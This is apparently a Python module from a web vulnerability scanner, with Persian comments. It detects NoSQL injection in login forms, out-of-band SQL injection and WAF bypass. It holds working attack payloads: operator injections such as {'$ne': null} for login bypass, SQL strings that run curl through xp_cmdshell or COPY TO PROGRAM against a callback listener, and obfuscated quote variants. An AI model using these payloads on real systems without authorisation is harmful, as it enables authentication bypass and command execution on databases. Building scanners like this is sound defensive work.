"""
آنالایزرهای تکمیلی تزریق (فعال):
  • NoSQL Injection (CWE-943): فرم لاگین و JSON با {"$ne": null} / {"$gt": ""}
  • Out-of-band SQLi (CWE-89): payloadهایی که دیتابیس را به listener اسکنر وصل می‌کنند
  • مقاومت WAF (CWE-693): آیا payloadهای مبهم‌شده همچنان به خطای SQL می‌رسند؟
"""

from __future__ import annotations

import json
import logging
import re

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from analyzers.sqli import ERROR_RE
from analyzers.sqli_surfaces import PASS_RE, USER_RE
from analyzers.ssrf import CallbackListener
from core.finding_factory import make_finding
from core.probe_utils import active_allowed, body_of, describe_request, fetch_target, has_testable_input, iter_targets, profile_name, status_of

logger = logging.getLogger("shadowscan.analyzers.sqli_extra")

FAILURE_WORDS = ("invalid", "incorrect", "wrong", "failed", "نادرست", "اشتباه", "not found", "unknown user")
NOSQL_PAYLOADS = ('{"$ne": null}', '{"$gt": ""}', '{"$regex": ".*"}')
WAF_VARIANTS = ("%27", "%2527", "/*'*/", "'/*!50000OR*/", "' OR '1'='1'/*")
BLOCKED_STATUSES = (403, 406, 429, 501)
MAX_TARGETS = 4


def _login_form(context):
    for form in getattr(context, "discovered_forms", None) or []:
        params = [str(p) for p in form.get("params") or []]
        if str(form.get("method", "")).upper() == "POST" and any(PASS_RE.search(p) for p in params):
            return {**form, "params": params}
    return None


def _fields(params):
    user = next((p for p in params if USER_RE.search(p)), params[0])
    password = next((p for p in params if PASS_RE.search(p)), params[-1])
    return user, password


class NoSqlInjectionAnalyzer(BaseAnalyzer):
    name = "nosql_injection"
    description = "NoSQL Injection با عملگرهای $ne/$gt در فرم لاگین و JSON (CWE-943)"
    phase = ScanPhase.VULN_TESTING
    category = "nosql_injection"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and _login_form(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("nosql: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []
        forms = [f for f in (getattr(context, "discovered_forms", None) or []) if str(f.get("method", "")).upper() == "POST" and any(PASS_RE.search(str(p)) for p in f.get("params") or [])][:3]
        findings: list[FindingResult] = []
        for raw_form in forms:
            form = {**raw_form, "params": [str(p) for p in raw_form["params"]]}
            user_field, pass_field = _fields(form["params"])
            data_base = {p: "x" for p in form["params"]} | {user_field: "shsnonexistent9q", pass_field: "wrongpass"}
            try:
                baseline = await session.request("POST", form["url"], data=data_base, follow_redirects=False)
            except Exception:
                continue
            base = body_of(baseline).lower()

            for payload in NOSQL_PAYLOADS:
                for mode in ("form", "json"):
                    data = {p: "x" for p in form["params"]} | {user_field: payload, pass_field: payload}
                    try:
                        if mode == "form":
                            response = await session.request("POST", form["url"], data=data, follow_redirects=False)
                        else:
                            response = await session.request("POST", form["url"], content=json.dumps({user_field: {"$ne": None}, pass_field: {"$ne": None}}), headers={"Content-Type": "application/json"})
                    except Exception:
                        continue
                    body = body_of(response).lower()
                    if status_of(response) in (200, 301, 302, 303) and not any(w in body for w in FAILURE_WORDS) and body != base:
                        findings.append(self._finding(target_url, form["url"], user_field, mode, payload, status_of(response)))
                        return findings
        return findings

    def _finding(self, target_url, url, field, mode, payload, status) -> FindingResult:
        return make_finding(
            title=f"NoSQL Injection در فرم لاگین (فیلد «{field}», {mode})",
            category="nosql_injection",
            location=url,
            target=target_url,
            description=f"با ارسال عملگر JSON «{payload}» به‌جای مقدار، پاسخ موفق (HTTP {status}) و متفاوت از پاسخ «رمز غلط» برگشت؛ سرست عملگرها را فیلتر نمی‌کند.",
            cwe_id="CWE-943",
            severity=Severity.HIGH,
            confidence=Confidence.TENTATIVE,
            parameter=field,
            http_method="POST",
            evidence_summary=f"{mode} {payload} → HTTP {status}",
            poc_payload=payload,
            evidence=[EvidenceResult(ev_type="request", title="درخواست تست", request_data=f"POST {url}\n{field}={payload}", payload=payload)],
        )


class SqlOobAnalyzer(BaseAnalyzer):
    name = "sqli_oob"
    description = "Out-of-band SQL Injection با listener محلی (CWE-89)"
    phase = ScanPhase.VULN_TESTING
    category = "sqli"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            return []
        listener = CallbackListener()
        try:
            await listener.start()
        except Exception:
            return []
        from analyzers.ssrf import callback_host

        host = callback_host()
        payloads = (
            f"'; COPY (SELECT '') TO PROGRAM 'curl {listener.url}'--",
            f"' AND UTL_HTTP.REQUEST('{listener.url}') IS NOT NULL--",
            f"'; EXEC master..xp_cmdshell 'curl {listener.url}'--",
            f"' UNION SELECT LOAD_FILE('\\\\\\\\{host}\\\\shs')--",
            f"'; SELECT UTL_INADDR.GET_HOST_ADDRESS('{host}')--",
        )
        findings: list[FindingResult] = []
        echoed: set[tuple[str, str]] = set()
        try:
            for target in iter_targets(context, max_urls=10)[:MAX_TARGETS]:
                before = len(listener.hits)
                for payload in payloads:
                    try:
                        response = await fetch_target(session, target, payload)
                    except Exception:
                        continue
                    if "SHADOWSCAN-SSRF" in body_of(response):
                        findings.append(self._finding(target_url, target, payload, "پاسخ سرور نشانگر listener را برگرداند."))
                        echoed.add((target["url"], target["param"]))
                        break
                if len(listener.hits) > before and (target["url"], target["param"]) not in echoed:
                    findings.append(self._finding(target_url, target, payloads[0], f"listener اسکنر بلافاصله بعد از این درخواست {len(listener.hits) - before} اتصال از سمت هدف گرفت؛ دیتابیس درخواست خروجی اجرا می‌کند."))
        finally:
            await listener.stop()
        return findings

    def _finding(self, target_url, target, payload, observation) -> FindingResult:
        return make_finding(
            title=f"Out-of-band SQL Injection در پارامتر «{target['param']}»",
            category="sqli",
            location=target["url"],
            target=target_url,
            description=observation,
            cwe_id="CWE-89",
            severity=Severity.CRITICAL,
            confidence=Confidence.CERTAIN,
            parameter=target["param"],
            http_method=target["method"],
            evidence_summary=observation[:200],
            poc_payload=payload,
            evidence=[EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, payload), payload=payload)],
        )


class WafBypassAnalyzer(BaseAnalyzer):
    name = "waf_bypass"
    description = "مقاومت WAF در برابر payloadهای مبهم‌شده‌ی SQL (CWE-693)"
    phase = ScanPhase.VULN_TESTING
    category = "waf_bypass"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            return []
        findings: list[FindingResult] = []
        for target in iter_targets(context, max_urls=8)[:MAX_TARGETS]:
            try:
                plain = await fetch_target(session, target, "'")
            except Exception:
                continue
            plain_blocked = status_of(plain) in BLOCKED_STATUSES
            plain_error = bool(ERROR_RE.search(body_of(plain)))
            for variant in WAF_VARIANTS:
                try:
                    response = await fetch_target(session, target, variant)
                except Exception:
                    continue
                if ERROR_RE.search(body_of(response)):
                    if plain_blocked:
                        findings.append(self._finding(target_url, target, variant, Severity.HIGH, f"payload ساده مسدود شد (HTTP {status_of(plain)}) ولی «{variant}» به خطای SQL رسید؛ WAF قابل دور زدن است."))
                    else:
                        findings.append(self._finding(target_url, target, variant, Severity.LOW, f"هیچ فیلترینگی روی «{variant}» نیست و خطای SQL برگشت؛ WAF فعالی دیده نشد."))
                    break
        return findings

    def _finding(self, target_url, target, variant, severity, observation) -> FindingResult:
        return make_finding(
            title=f"دور زدن WAF با «{variant}» در پارامتر «{target['param']}»",
            category="waf_bypass",
            location=target["url"],
            target=target_url,
            description=observation,
            cwe_id="CWE-693",
            severity=severity,
            confidence=Confidence.FIRM,
            parameter=target["param"],
            http_method=target["method"],
            evidence_summary=observation[:200],
            poc_payload=variant,
            evidence=[EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, variant), payload=variant)],
        )


def _unused(*_):  # pragma: no cover
    return re.compile("")
